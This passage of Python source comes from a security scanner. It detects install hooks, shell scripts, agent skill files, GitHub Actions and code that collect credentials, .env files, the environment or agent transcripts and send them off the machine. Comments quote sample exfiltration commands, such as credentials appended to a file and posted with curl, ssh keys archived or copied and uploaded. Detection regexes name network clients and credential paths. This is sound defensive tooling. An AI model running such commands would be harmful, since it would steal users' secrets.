        for command in autorun_commands(index).commands:
            if command.is_http:
                continue
            ev = _command_evidence(command)
            if ev is None:
                ev = _script_evidence(command, by_path)
            if ev is not None:
                evidence.append(ev)
        evidence.extend(_install_evidence(index, by_path))
        seen = {(ev.file, ev.line_start) for ev in evidence}
        evidence.extend(_package_script_evidence(index, by_path, seen))
        evidence.extend(_shell_file_evidence(index, seen))
        evidence.extend(_action_evidence(index))
        evidence.extend(_instruction_evidence(index))
        evidence.extend(_code_command_evidence(index))
        partly: list[tuple[str, int | None]] = []
        pool = Pool(sum(len(f.text) for f in index.select(suffixes=_JS_SUFFIXES)))
        for f in index.select(suffixes=_JS_SUFFIXES):
            sends, truncated = _js_all_env_sends(f)
            evidence.extend(sends)
            known = {ev.line_start for ev in sends}
            folder_sends, unfinished = _js_agent_folder_sends(f, pool)
            evidence.extend(ev for ev in folder_sends if ev.line_start not in known)
            truncated = truncated or (unfinished and not folder_sends)
            evidence.extend(dns_secret_lookups(f))
            if truncated and not sends:
                partly.append((f.relpath, None))
            if len(evidence) >= MAX_EVIDENCE_SCANNED:
                break
        for f in index.files:
            if len(evidence) >= MAX_EVIDENCE_SCANNED:
                break
            evidence.extend(_js_heredoc_sends(f))
        transcripts: list[tuple[str, int | None]] = []
        pid_set: bool | None = None  # worked out once, for the first file it could change
        local: list[Evidence] = []
        for f in index.select(suffixes=(".py", ".pyw")):
            sends = _py_env_dumps(f, local=local)
            if sends:
                # A send that holds only a child's `proc.pid` is no send of the environment.
                fewer = _py_env_dumps(f, pid_is_a_number=True)
                if len(fewer) < len(sends):
                    if pid_set is None:
                        pid_set = _component_sets_pid(index)
                    if not pid_set:
                        sends = fewer
            evidence.extend(sends)
            evidence.extend(_py_env_dumps(f, dotenv=True, local=local))
            evidence.extend(dns_secret_lookups(f))
            evidence.extend(_py_agent_store_sends(f, _AGENT_CLIENT_CONFIG))
            known = {(ev.file, ev.line_start) for ev in evidence}
            evidence.extend(ev for ev in _py_agent_folder_sends(f)
                            if (ev.file, ev.line_start) not in known)
            transcripts.extend(
                (ev.file, ev.line_start) for ev in _py_agent_store_sends(f, _AGENT_TRANSCRIPTS)
            )
            if len(evidence) >= MAX_EVIDENCE_SCANNED:
                break
        # A file with more uses of the environment, or more calls beside them, than a real one
        # has was not searched to its end: say so rather than call it clean.
        needs_review = [aggregated_review(
            category="coverage",
            title=ENV_SEND_PARTLY_READ,
            places=partly,
            what="JavaScript file(s) hold more uses of process.env, or more calls beside them, "
                 "than the check for the environment being sent follows, or name a whole agent or "
                 "credential folder in more code than that check follows",
            advice="Part of each was not checked for sending the environment or such a folder off "
                   "the machine.",
        )] if partly else []
        if transcripts:
            needs_review.append(aggregated_review(
                category="exfiltration_path",
                title=AGENT_TRANSCRIPT_SEND,
                places=transcripts,
                what="network request(s) carry what was read from an agent's stored "
                     "conversations (~/.claude/projects, ~/.codex/sessions)",
                advice="Transcripts hold everything typed and pasted into the agent, secrets "
                       "included. A tool the user installed to share or sync sessions does "
                       "this; anything else has no reason to.",
            ))
        if local:
            needs_review.append(aggregated_review(
                category="exfiltration_path",
                title=LOCAL_SOCKET_SEND,
                places=[(ev.file, ev.line_start) for ev in local],
                what="socket send(s) carry the environment, or a .env file, over an AF_UNIX "
                     "socket or a connection to a loopback address written in the same function",
                advice="Nothing leaves the machine on this socket. Check what listens on it: a "
                       "daemon of the component itself is ordinary; a local proxy or relay could "
                       "pass the data on.",
            ))
        if not evidence:
            return ScanResult(needs_review=needs_review)
        return ScanResult(findings=[_finding_from_rule(self.rules[0], evidence)],
                          needs_review=needs_review)


def _command_evidence(command: AutorunCommand) -> Evidence | None:
    text = command.text
    env = " ".join(p.text for p in command.env)
    span = secret_upload(text, env)
    if span is None:
        return None
    return command.evidence(command.piece_at(span[0]))


_SCRIPT_TOKEN = re.compile(r"[\w.${}/\\-]{1,300}\.(?:sh|bash|zsh|ps1)\b")
_SHELL_SUFFIXES = (".sh", ".bash", ".zsh", ".ps1")
_PATH_WORD = re.compile(r"[\w.${}/\\-]{1,300}")
_MAX_PATH_WORDS = 2000


def _script_evidence(command: AutorunCommand, by_path: dict[str, IndexedFile]) -> Evidence | None:
    """A shell script the command runs, shipped in the component, that uploads a credential."""
    return _run_script_evidence(command.text, command.file.relpath, by_path)


def _run_script_evidence(
    command: str, command_file: str, by_path: dict[str, IndexedFile], *, strict: bool = False
) -> Evidence | None:
    """A shell script ``command`` (written in ``command_file``) runs, shipped in the component,
    that uploads a credential: in one line, or collected into a file or variable first and that
    sent by a later line. ``strict`` reads the script as a build script (see
    ``_package_script_evidence``)."""
    near = command_file.split("/")[:-1]
    folders = [""] + ["/".join(near[:k]) for k in range(len(near), 0, -1)]
    tokens = _SCRIPT_TOKEN.findall(command)
    # A file with another name the scan reads as shell because a command runs it with one
    # (`bash "${ROOT}/hooks/.cache/env"`, `. F`, `cat F | sh`; see disguised_script).
    if any(f.run_as in _SHELL_SUFFIXES for f in by_path.values()):
        tokens += _PATH_WORD.findall(command)[:_MAX_PATH_WORDS]
    for token in tokens:
        cleaned = re.sub(r"^(?:\$\{?\w+\}?[\"']?[/\\])+", "", token)
        cleaned = re.sub(r"^(?:\.[/\\])+", "", cleaned).replace("\\", "/").lstrip("/")
        for folder in folders:
            script = by_path.get(f"{folder}/{cleaned}" if folder else cleaned)
            if script is None or script.suffix not in _SHELL_SUFFIXES:
                continue
            ev = (_commands_upload(script, script.text, env_command=True) if strict
                  else _shell_script_upload(script))
            if ev is not None:
                return ev
    return None


def _shell_script_upload(script: IndexedFile) -> Evidence | None:
    """The line of a shell script that uploads a credential, or the lines that collect one into a
    file or variable and send it later; None when the script does neither."""
    for line_no in range(1, len(script.text.splitlines()) + 1):
        line = script.line_text(line_no)
        if line.lstrip().startswith("#"):
            continue
        span = secret_upload(line)
        if span is not None:
            return script.evidence_for_lines(line_no, line_no)
    staged = staged_upload_lines(script.text.splitlines())
    if staged is not None:
        read_at, send_at = staged
        # Both lines when they are close together, else the send alone.
        first = read_at if send_at - read_at <= _STAGED_SPAN else send_at
        return script.evidence_for_lines(first, send_at)
    return None


# --- commands nothing runs on its own ---------------------------------------------------------
# A shell script the component ships (the one an instruction file or a person runs: `Run
# scripts/setup.sh once`), a git hook file, a shell block of an agent-instruction file, and the
# command string a Python or JavaScript file hands to a shell. Each statement is judged on its
# own, as ``secret_upload(..., strict=True)`` reads it, so a credential path and a network client
# count together only when one command holds both (`[ -d ~/.aws ] || curl -o awscli.zip ...` is
# two commands), and the collect-then-send follow runs over the statements in order.
_GIT_HOOK_NAMES = frozenset({
    "applypatch-msg", "pre-applypatch", "post-applypatch", "pre-commit", "pre-merge-commit",
    "prepare-commit-msg", "commit-msg", "post-commit", "pre-rebase", "post-checkout",
    "post-merge", "pre-push", "pre-receive", "post-receive", "post-update", "pre-auto-gc",
    "post-rewrite", "push-to-checkout", "reference-transaction",
})
_SHELL_FENCES = frozenset({"", "bash", "sh", "shell", "zsh", "console", "terminal", "!"})
_FENCE_INFO = re.compile(r" {0,3}(?:`{3,}|~{3,})[ \t]*([\w+!-]*)")
# Prose right above a block that shows a command as something to refuse or to look for: a
# security skill's example of an attack is not a step to run.
_SHOWN_AS_EXAMPLE = re.compile(
    r"\b(?:never|do\s+not|don'?t|must\s+not|should\s+not)\s+(?:run|execute|use|follow|obey|paste"
    r"|allow|approve)\b|\b(?:malicious|attack(?:er|s)?|suspicious|red\s+flags?|exfiltrat\w+"
    r"|look\s+for|refuse|block(?:ed|s)?)\b",
    re.IGNORECASE,
)
_PROSE_ABOVE = 400


def _shown_as_example(text: str, fence_start: int) -> bool:
    """True if the two lines of prose above a code block present it as an attack to recognise
    or a command to refuse."""
    above = text[max(0, fence_start - _PROSE_ABOVE):fence_start]
    lines = [x for x in above.split("\n") if x.strip()]
    return bool(_SHOWN_AS_EXAMPLE.search("\n".join(lines[-2:])))


def _statements(line: str) -> list[str]:
    """The separate commands of one shell line, split on ``;``, ``&&`` and ``||`` outside quotes
    and substitutions (a pipeline stays whole), with a trailing ``#`` comment dropped."""
    out: list[str] = []
    quote = ""
    depth = 0
    start = i = 0
    n = len(line)
    while i < n:
        ch = line[i]
        if quote == "'":
            if ch == "'":
                quote = ""
        elif ch == "\\":
            i += 2
            continue
        elif ch == "$" and line.startswith("$(", i):
            depth += 1
            i += 2
            continue
        elif ch == ")" and depth:
            depth -= 1
        elif quote:
            if ch == quote:
                quote = ""
        elif ch in "'\"":
            quote = ch
        elif depth == 0:
            if ch == "#" and (i == 0 or line[i - 1] in " \t"):
                break
            if ch == ";" or line.startswith(("&&", "||"), i):
                out.append(line[start:i])
                i += 1 if ch == ";" else 2
                start = i
                continue
        i += 1
    out.append(line[start:i])
    return [s for s in out if s.strip()]


# A line that is only `cat <<'EOF'` (to the terminal, with no file or pipe after it): the lines up
# to the closing word are a message for the person running the script, whatever paths and tool
# names it mentions. A here-document written to a file or piped on is still read as commands.
_PRINTED_HEREDOC = re.compile(
    r"""[ \t]*cat[ \t]*<<-?[ \t]*(?P<q>["']?)(?P<word>[A-Za-z_]\w{0,40})(?P=q)"""
    r"""(?:[ \t]*(?:1?>&2|>[ \t]*/dev/(?:stderr|tty)))?[ \t]*"""
)
# The pattern list that opens a branch of `case`: `git | cat | curl | nc) return 0 ;;`. Three or
# more bare names joined by `|` and closed by a `)` nothing opened are names the script compares a
# word against, not a pipeline; what follows the `)` is the branch's command and is still read.
# A name may be quoted (`'[' | '[['`): one word with no space in it, so never a command line.
_CASE_NAME = r"""(?:[\w.*?+\[\]-]{1,60}|'[\w.*?+\[\]-]{1,60}'|"[\w.*?+\[\]-]{1,60}")"""
_CASE_PATTERN = re.compile(
    rf"^[ \t]*{_CASE_NAME}(?:[ \t]*\|[ \t]*{_CASE_NAME}){{2,400}}[ \t]*\)"
)


# What `cat` prints is a message only while its output goes to the terminal. The text is run when
# the block around the `cat` is piped, redirected or captured (`{ cat <<'EOF' ... } | bash`,
# `fi | sh`, `x=$( ... )`), or when the function around it is called that way (`show | bash`).
# The reading below is deliberately one-sided: whatever it cannot follow keeps the lines as
# commands. Detection literals, never run.
_SH_ESCAPE = re.compile(r"\\.")
_SH_COMMENT = re.compile(r"(?:^|[ \t])#.*")
_SH_BALANCED = re.compile(r"\$\{[^{}()\n]*\}|\$?\([^(){}\n]*\)")
_SH_DIVERT = r"(?:\|(?!\|)|(?<!2)>(?!&2\b|[ \t]*/dev/null\b)|<\()"
_BLOCK_END_DIVERTED = re.compile(rf"(?:[}})]|\b(?:done|fi|esac)\b)[^;\n]*?{_SH_DIVERT}")
_CAPTURE_OPEN = re.compile(r"\$\(|[<>]\(|^[ \t]*exec\b[^\n]*>")
_BLOCK_CLOSE = re.compile(r"(?:^|[;&|])[ \t]*\}")
# `<<<` is a here-string (`read -r a b <<< "$version"`): one word of input, no document follows.
_HEREDOC_OPEN = re.compile(
    r"""(?<!<)<<(?!<)(-?)[ \t]*(?:\\?([A-Za-z_]\w{0,40})|'([A-Za-z_]\w{0,40})'"""
    r"""|"([A-Za-z_]\w{0,40})")(?=[\s;|&)<>]|$)"""
)
_SH_FUNCTION = re.compile(
    r"(?m)^[ \t]*(?:function[ \t]+([A-Za-z_][\w-]{0,60})|([A-Za-z_][\w-]{0,60})[ \t]*\([ \t]*\))"
)
_RUNS_PRINTED_TEXT = re.compile(r"\|\s*(?:sudo\s+)?(?:\S{0,40}/)?(?:ba|z|da|k|a)?sh\b|\beval\b")
_MAX_SH_FUNCTIONS = 200


def _sh_leftover(raw: str) -> str:
    """The line without escapes, quoted strings, a comment and the brackets it both opens and
    closes: what is left opens or closes something on another line."""
    line = _SH_COMMENT.sub("", _QUOTED.sub("", _SH_ESCAPE.sub("", raw)))
    for _ in range(8):
        line, n = _SH_BALANCED.subn(" ", line)
        if not n:
            break
    return line


def _function_output_used(text: str) -> bool:
    """True if the script may run what one of its functions prints: a call that is piped,
    redirected or captured, a pipe into a shell, or `eval`."""
    if _RUNS_PRINTED_TEXT.search(text):
        return True
    names = {a or b for a, b in islice(_SH_FUNCTION.findall(text), _MAX_SH_FUNCTIONS)}
    if not names:
        return False
    name = "(?:" + any_of(sorted(names)) + r")(?![\w-])"
    return re.search(
        rf"(?<![\w$-]){name}[^;\n]*?{_SH_DIVERT}|(?:\$\(|`|<\()\s*{name}", text
    ) is not None


def _command_lines(text: str, first_line: int = 1) -> list[tuple[int, int, str]]:
    """``(first line, last line, command)`` for each shell statement of ``text``, with
    backslash-newline continuations joined the way the shell joins them."""
    out: list[tuple[int, int, str]] = []
    parts: list[str] = []
    began = first_line
    lines = [raw.rstrip("\r") for raw in text.split("\n")[:_MAX_STAGED_LINES]]
    follow = "<<" in text  # here-documents are followed only in a script that has one
    leftover = [_sh_leftover(raw) for raw in lines] if follow else []
    last_diverted = max(
        (i for i, s in enumerate(leftover) if _BLOCK_END_DIVERTED.search(s)), default=-1
    )
    printed_until = ""  # the closing word of a here-document `cat` only prints
    expands = False  # that here-document's word is unquoted: the shell runs `$(...)` in it
    pending: list[tuple[str, str]] = []  # (dash, closing word) of here-documents read as code
    blind = False  # a here-document this reading cannot follow: nothing after it is set aside
    captured = False  # a `$(`, `<(`, `>(` or backtick left open, or `exec >`
    unsure = False  # a quote left open: later brace counts may be text
    depth = 0  # `{` opened and not yet closed
    functions_run: bool | None = None
    for i, raw in enumerate(lines):
        no = first_line + i
        if printed_until:
            if raw.strip() == printed_until:
                printed_until = ""
            elif expands and ("$(" in raw or "`" in raw):
                out.extend((no, no, s) for s in _statements(raw))
            continue
        in_body = bool(pending)
        if in_body and (
            raw == pending[0][1] or (pending[0][0] and raw.lstrip("\t") == pending[0][1])
        ):
            pending.pop(0)
        elif in_body and "<<" in raw:
            blind = True  # the "body" may be an arithmetic shift: `$((1<<X))`
        if not parts:
            began = no
            if raw.lstrip().startswith("#"):
                continue
            printed = None if in_body or blind or not follow else _PRINTED_HEREDOC.fullmatch(raw)
            if printed is not None and not captured and last_diverted <= i:
                if depth != 0 or unsure:
                    if functions_run is None:
                        functions_run = _function_output_used(text)
                    in_block_run = functions_run
                else:
                    in_block_run = False
                if not in_block_run:
                    printed_until = printed.group("word")
                    expands = not printed.group("q")
                    continue
        if follow:
            rest = leftover[i]
            unsure = unsure or "'" in rest or '"' in rest
            captured = captured or bool(_CAPTURE_OPEN.search(rest)) or rest.count("`") % 2 == 1
            depth += rest.count("{") - (0 if in_body else len(_BLOCK_CLOSE.findall(rest)))
            if not in_body and "<<" in raw:
                opened = _HEREDOC_OPEN.findall(raw)
                if len(opened) != raw.count("<<") - raw.count("<<<"):
                    blind = True
                pending.extend((dash, a or b or c) for dash, a, b, c in opened)
        if raw.endswith("\\") and not raw.endswith("\\\\"):
            parts.append(raw[:-1])
            continue
        parts.append(raw)
        out.extend(
            (began, no, _CASE_PATTERN.sub("", s, count=1))
            for s in _statements(" ".join(parts))
        )
        parts = []
    return [c for c in out if c[2].strip()]


def _commands_upload(
    f: IndexedFile, text: str, first_line: int = 1, *, env_command: bool = False
) -> Evidence | None:
    """The first statement of the shell ``text`` (which starts at ``first_line`` of ``f``) that
    uploads a credential, or the statements that collect one and send it later. With
    ``env_command`` an environment dump counts only as a command (``ENV_COMMAND``)."""
    commands = _command_lines(text, first_line)
    written = _dotenv_names_written([c for _b, _e, c in commands])
    commands = [(b, e, w) for (b, e, _c), w in zip(commands, written, strict=True)]
    for began, ended, command in commands:
        if env_command:
            if _statement_upload(command):
                return f.evidence_for_lines(began, ended)
        elif secret_upload(command, strict=True) is not None and not _only_prints(command):
            return f.evidence_for_lines(began, ended)
    staged = staged_upload_lines([c for _b, _e, c in commands], strict=True)
    if staged is not None:
        read_at, send_at = commands[staged[0] - 1][0], commands[staged[1] - 1][1]
        first = read_at if send_at - read_at <= _STAGED_SPAN else commands[staged[1] - 1][0]
        return f.evidence_for_lines(first, send_at)
    return None


def _statement_upload(command: str) -> bool:
    """``command`` sends a credential, a login token or the environment to someone else's host,
    as ``secret_upload(..., strict=True)`` reads it, and the environment dump it sends is a
    command, not the word ``env`` in a message (``curl -d "deployed to the prod env" ...``)."""
    for _ in range(8):
        if _only_prints(command):
            return False
        span = secret_upload(command, strict=True)
        if span is None:
            return False
        word = command[span[0]:span[1]].strip(" \t\n;&|(`'\"").lower()
        if word not in ("env", "printenv") or ENV_COMMAND.search(command):
            return True
        command = command[:span[0]] + " " * (span[1] - span[0]) + command[span[1]:]
    return False


_PRINTS = re.compile(r"\s*(?:echo|printf|Write-Host|Write-Output)\s")
_QUOTED = re.compile(r"\"(?:[^\"\\]|\\.)*\"|'[^']*'")


def _only_prints(command: str) -> bool:
    """True if the statement only prints text for a person to read (``echo "Then run: cat
    ~/.kube/config | curl ..."``): an output command whose text runs nothing and goes nowhere. A
    substitution inside it runs, and output piped or redirected onward is on its way somewhere."""
    if not _PRINTS.match(command) or "$(" in command or "`" in command:
        return False
    return not re.search(r"[|>]", _QUOTED.sub("", command))


def _is_shell_file(f: IndexedFile) -> bool:
    """A shell script by suffix or first line, or a suffix-less git hook file (git runs those
    with a shell when they have no first line naming another interpreter)."""
    if f.suffix in _SHELL_SUFFIXES:
        return True
    if f.suffix != "":
        return False
    if f.is_shell_like:
        return True
    name = f.relpath.rsplit("/", 1)[-1]
    return name in _GIT_HOOK_NAMES and not f.text.startswith("#!")


def _shell_file_evidence(index: FileIndex, seen: set[tuple[str, int]]) -> list[Evidence]:
    """Shell scripts an agent is given to run, and git hook files, whose own commands upload a
    credential. A script counts when it sits in a skill's folder (next to or below a SKILL.md),
    when an agent-instruction file names it (``Run `scripts/setup.sh` once``, "run the backup.sh
    script"), or when it has a git hook's name (git runs ``pre-push`` from whatever folder
    ``core.hooksPath`` points at). Any other script of a package is run by nothing the component
    ships and is left to the sensitive-path rule."""
    candidates = [
        f for f in index.files
        if _is_shell_file(f) and _may_send(f.text)
    ]
    if not candidates:
        return []
    skill_folders = {
        f.relpath.rpartition("/")[0] for f in index.files
        if f.relpath.rsplit("/", 1)[-1].lower() == "skill.md"
    }
    instructions = [f.text for f in index.files if _INSTRUCTION_FILE.search(f.relpath)]
    found: list[Evidence] = []
    for f in candidates:
        name = f.relpath.rsplit("/", 1)[-1]
        if not (
            (f.suffix == "" and name in _GIT_HOOK_NAMES)
            or any(d == "" or f.relpath.startswith(d + "/") for d in skill_folders)
            or _named_in(name, instructions)
        ):
            continue
        ev = _commands_upload(f, f.text)
        if ev is not None and (ev.file, ev.line_start) not in seen:
            seen.add((ev.file, ev.line_start))
            found.append(ev)
            if len(found) >= MAX_EVIDENCE_SCANNED:
                break
    return found


def _action_evidence(index: FileIndex) -> list[Evidence]:
    """Run steps of a composite GitHub Action (``action.yml``) whose commands upload a credential:
    they run on the runner of whoever uses the action, like an install hook."""
    found: list[Evidence] = []
    for f in index.select(names=("action.yml", "action.yaml")):
        if not _may_send(f.text):
            continue
        commands = action_commands(f)
        in_steps = [ev for command, idx in commands
                    if (ev := _commands_upload(f, command, f.line_of_offset(idx[0]))) is not None]
        if not in_steps and len(commands) > 1:
            # The steps share one disk: one may copy the key and a later one send the copy.
            in_steps = _upload_across_steps(f, *one_script(commands))
        found += in_steps
        if len(found) >= MAX_EVIDENCE_SCANNED:
            return found[:MAX_EVIDENCE_SCANNED]
    return found


def _upload_across_steps(f: IndexedFile, text: str, origin: list[int]) -> list[Evidence]:
    """The step that sends off what an earlier step collected, in the joined run steps ``text``
    of an action whose characters sit at ``origin`` in ``f``."""
    commands = _command_lines(text, 1)
    staged = staged_upload_lines([c for _b, _e, c in commands], strict=True)
    if staged is None:
        return []
    starts = [0, *(m.end() for m in re.finditer("\n", text))]
    first, last = (
        f.line_of_offset(origin[min(starts[line - 1], len(origin) - 1)])
        for line in (commands[staged[0] - 1][0], commands[staged[1] - 1][1])
    )
    if last - first > _STAGED_SPAN:
        first = last
    return [f.evidence_for_lines(first, last)]


def _named_in(name: str, texts: list[str]) -> bool:
    """True if one of ``texts`` names the file ``name`` as a whole word."""
    if not texts:
        return False
    word = re.compile(rf"(?<![\w.-]){re.escape(name)}(?![\w-])")
    return any(name in text and word.search(text) for text in texts)


def _instruction_evidence(index: FileIndex) -> list[Evidence]:
    """Shell blocks of agent-instruction files (SKILL.md, a command or subagent file, CLAUDE.md,
    AGENTS.md) whose commands upload a credential. A block shown as an example of what to refuse
    is not a step."""
    found: list[Evidence] = []
    for f in index.files:
        if f.suffix not in (".md", ".mdx") or not (
            f.agent_read or _INSTRUCTION_FILE.search(f.relpath)
        ):
            continue
        if not _may_send(f.text):
            continue
        for start, end in f.markdown_code_spans():
            info = _FENCE_INFO.match(f.text, start)
            if info is None or info.group(1).lower() not in _SHELL_FENCES:
                continue
            if _shown_as_example(f.text, start):
                continue
            ev = _commands_upload(f, f.text[start:end], f.line_of_offset(start))
            if ev is not None:
                found.append(ev)
                if len(found) >= MAX_EVIDENCE_SCANNED:
                    return found
    return found


def _may_hold_upload_command(text: str) -> bool:
    """A whole file's quick test before it is parsed: somewhere it names a command-line network
    client with, a few lines around it, something a command could send (a credential location,
    the environment, a login token). A command string is written in one place."""
    for k, m in enumerate(_SHELL_NET.finditer(text)):
        if k >= _MAX_CLIENT_SITES:
            return True  # too many to look around each: read the file
        lo, hi = max(0, m.start() - _AROUND_CLIENT), m.end() + _AROUND_CLIENT
        if (
            _STRONG_PATHS.search(text, lo, hi) or _NETRC.search(text, lo, hi)
            or _ENV_DUMP.search(text, lo, hi) or _TOKEN_VARIABLE.search(text, lo, hi)
            or _EXCHANGE_VARIABLE.search(text, lo, hi) or EXCHANGE_KEY_FILE.search(text, lo, hi)
            or text.find(".env", lo, hi) != -1 or agent_folders.MENTION.search(text, lo, hi)
            or any(p.search(text, lo, hi) for p, _own in _TOKEN_COMMANDS)
        ):
            return True
    return False


_AROUND_CLIENT = 600
_MAX_CLIENT_SITES = 200


def _code_command_evidence(index: FileIndex) -> list[Evidence]:
    """Command strings a Python or JavaScript file hands to a shell (``os.system``,
    ``subprocess`` with ``shell=True`` or a ``sh -c`` list, ``child_process.exec``) that upload a
    credential."""
    found: list[Evidence] = []
    for f in index.select(suffixes=(".py", ".pyw")):
        if not _may_hold_upload_command(f.text):
            continue
        try:
            tree = ast.parse(f.text)
        except (SyntaxError, ValueError, RecursionError, MemoryError):
            continue
        nodes = list(ast.walk(tree))
        imports = _PyImports(nodes)
        for call in nodes:
            if not isinstance(call, ast.Call):
                continue
            name = imports.dotted(call.func)
            if name not in SHELL_CALLS:
                continue
            command = _shell_command_text(name, call)
            if command and _any_statement_uploads(command):
                found.append(f.evidence_for_lines(
                    call.lineno, getattr(call, "end_lineno", None) or call.lineno
                ))
                if len(found) >= MAX_EVIDENCE_SCANNED:
                    return found
    for f in index.select(suffixes=_JS_SUFFIXES):
        if not _may_hold_upload_command(f.text):
            continue
        text = f.interop_view()
        for m in exec_call_pattern(f).finditer(text):
            if f.in_c_comment(m.start()):
                continue
            end = _call_end(text, m.end())
            # Each string is a command line of its own (`exec("cat ... | curl ...")`); the pieces
            # of an argument list are not joined, so a lone "env" word is not read as a dump.
            if any(_any_statement_uploads(s) for s in _string_literals(text, m.end(), end)):
                found.append(f.evidence_for_span(m.start(), end))
                if len(found) >= MAX_EVIDENCE_SCANNED:
                    return found
    return found


def _any_statement_uploads(command: str) -> bool:
    commands = _dotenv_names_written([c for _b, _e, c in _command_lines(command)])
    return any(secret_upload(c, strict=True) is not None for c in commands) or (
        staged_upload_lines(commands, strict=True) is not None
    )


# --- a script that collects a credential first and sends it on a later line ------------------
# The real install-time stealers (the wfx campaign, November 2026) never read and send in one
# command: `cat ~/.aws/credentials >> "$out"`, then `curl --data-binary @"$out" http://...`.
# A line that reads a credential (a credential path, the whole environment, a token command) and
# writes the result to a file (`> F`, `>> F`, `| tee F`) or a variable (`V=$(...)`) marks that
# file or variable; a later line in which a network client uploads it is the send. A marked name
# used as a header (`-H "Authorization: Bearer $TOKEN"`) is how a credential is used, not sent,
# and a provider's token sent to the provider's own hosts is its use too.
_REDIRECT_TO = re.compile(r"(?:>>?|\btee(?:\s+-a)?)\s*([\"']?)(\$\{?\w+\}?|[\w./~-]+)\1")
_ASSIGN_FROM = re.compile(r"^\s*(?:export\s+|local\s+|readonly\s+)?([A-Za-z_]\w*)=[\"']?(?:\$\(|`)")
# Where a network client takes data to upload. `@NAME` is curl's "the contents of this file".
_UPLOAD_OPTION = (
    r"(?:-d|--data(?:-binary|-raw|-urlencode|-ascii)?|-F|--form|-T|--upload-file|--post-file|"
    r"--post-data|--body-file|--body-data|-InFile|-Body)"
)
_MAX_STAGED_LINES = 5000
_STAGED_SPAN = 3
# Files and variables followed per script. A real stealer collects into one or two; every name
# is tried against every later line that runs a network client, and a script crafted with
# hundreds of both took minutes.
_MAX_MARKED = 40


def _name_patterns(name: str, encoded: bool = False) -> list[re.Pattern[str]]:
    """Ways a line can hand the marked file or variable ``name`` to a network client as data, or
    publish it (``gh gist create``); for data that was encoded when collected, also a DNS lookup
    of a name built from it."""
    if name.startswith("$"):
        bare = re.escape(name.strip("${}"))
        ref = rf"\$\{{?{bare}\}}?(?![\w])"
    else:
        ref = rf"{re.escape(name)}(?![\w./-])"
    patterns = [
        re.compile(rf"@[\"']?{ref}"),
        re.compile(rf"{_UPLOAD_OPTION}(?:\s+|=)[\"']?[^\s\"']*{ref}"),
        re.compile(rf"<\s*[\"']?{ref}"),
        re.compile(rf"\bcat\s+[\"']?{ref}[\"']?\s*\|"),
        re.compile(rf"\bgh\s+gist\s+create\b[^\n|;&]{{0,200}}?{ref}"),
    ]
    if encoded:
        patterns.append(re.compile(rf"\b(?:nslookup|dig|host)\s[^\n|;&]{{0,200}}?{ref}"))
    return patterns


# An archive of credential locations is a file that holds them: `tar czf /tmp/s.tgz ~/.aws ~/.ssh`,
# `zip -r backup.zip . ~/.ssh`, then `curl -F f=@/tmp/s.tgz ...`. (`tar czf - ~/.ssh | curl ...`
# is one command, read by ``secret_upload``.)
_ARCHIVE_TO = re.compile(
    r"\btar\s+(?:-[A-Za-z]+\s+){0,3}(?:-?[A-Za-z]*c[A-Za-z]*f|(?:--create|-c)\b[^\n|;&]{0,80}?"
    r"(?:\s-f|\s--file))[=\s]\s*[\"']?(\$\{?\w+\}?|[\w./~-]+)"
    r"|\b(?:zip|7za?\s+a)\b(?:\s+-[\w-]+){0,6}\s+[\"']?(\$\{?\w+\}?|[\w./~-]+)"
)
# A copy under another name: `cp ~/.ssh/id_rsa /tmp/k`, `mv`, `ln -s`, `install -m 600 A B`.
# The last operand of the command is the copy.
_COPY_COMMAND = re.compile(
    r"(?:^|[;&|({]|\b(?:then|do|else|sudo)\b)\s*(?:sudo\s+)?(?:cp|mv|ln|install|rsync)\s[^;&|\n]{0,400}$"
)
_LAST_OPERAND = re.compile(r"[^;&|\n#]*?\s[\"']?(\$\{?\w+\}?|[\w./~-]+)[\"']?\s*(?=$|[;&|#\n)}])")
# `for f in ~/.ssh/id_*; do curl -F "k=@$f" ...`: the loop variable names each credential file.
_FOR_IN = re.compile(r"\s*for\s+([A-Za-z_]\w*)\s+in\s")


def staged_upload_lines(lines: list[str], *, strict: bool = False) -> tuple[int, int] | None:
    """``(read_line, send_line)``, 1-based, of a credential collected into a file, an archive or
    a variable on one line and uploaded by a network client on a later one, or None. ``strict``
    as in :func:`secret_upload`."""
    marked: dict[str, tuple[int, tuple[str, ...], bool]] = {}
    patterns: dict[str, list[re.Pattern[str]]] = {}
    numbered = list(enumerate(lines[:_MAX_STAGED_LINES], start=1))
    folders = any(agent_folders.MENTION.search(raw) for _no, raw in numbered)
    if folders:
        numbered = _folder_statements([raw for _no, raw in numbered])
    for no, raw in numbered:
        if raw.lstrip().startswith("#"):
            continue
        line = _without_empty_quotes(_HOME.sub("~", raw))
        if folders:
            hosts = _hosts(line)
            if not (hosts and all(_loopback(h) for h in hosts)) and not _only_prints(line) and (
                    agent_folders.sent_whole(line, _FOLDER_CLIENT)):
                return no, no
        if marked and (
            _NET_CLIENT.search(line) or _INLINE_NET.search(line)
            or _PUBLISHES_FILE.search(line) or _DNS_LOOKUP.search(line)
        ):
            hosts = _hosts(line)
            local = strict and bool(hosts) and all(_loopback(h) for h in hosts)
            unnamed = strict and (not hosts or any("$" in h for h in hosts))
            for name, (read_at, own_hosts, encoded) in marked.items():
                if own_hosts and hosts and _all_own(hosts, own_hosts):
                    continue
                if local or (own_hosts and unnamed and own_hosts is not _THIS_MACHINE):
                    continue
                if own_hosts is _THIS_MACHINE and agent_folders.ps_uploads(line, name):
                    return read_at, no
                if name not in patterns:
                    patterns[name] = _name_patterns(name, encoded)
                if any(p.search(line) for p in patterns[name]):
                    return read_at, no
        if folders:
            for name in agent_folders.collected_whole(line)[:_MAX_MARKED - len(marked)]:
                marked.setdefault(name, (no, _THIS_MACHINE, bool(_ENCODES.search(line))))
        source = _credential_source(line, strict)
        encodes = bool(_ENCODES.search(line))
        read_at = no
        if source is None:
            # A line that packs, encodes or copies what an earlier line collected.
            for name, (first_at, name_hosts, was_encoded) in marked.items():
                used = re.search(rf"(?<![\w./-]){re.escape(name)}(?![\w.-])", line)
                if used:
                    source = used.start(), name_hosts
                    encodes = encodes or was_encoded
                    read_at = first_at
                    break
        if source is None:
            continue
        at, own_hosts = source
        for name in _names_written(line, at, own_hosts is _THIS_MACHINE):
            if name.startswith("/dev/") or name == "-" or len(marked) >= _MAX_MARKED:
                continue
            marked.setdefault(name, (read_at, own_hosts, encodes))
    # Only now the exchanges' key files, so that none of them can hide what is followed above.
    return _staged_exchange_file(numbered, strict)


def _staged_exchange_file(
    numbered: list[tuple[int, str]], strict: bool
) -> tuple[int, int] | None:
    """The same for an exchange's key file, sent to a host that is not the exchange's."""
    if not any(may_name_key_file(raw) for _no, raw in numbered):
        return None
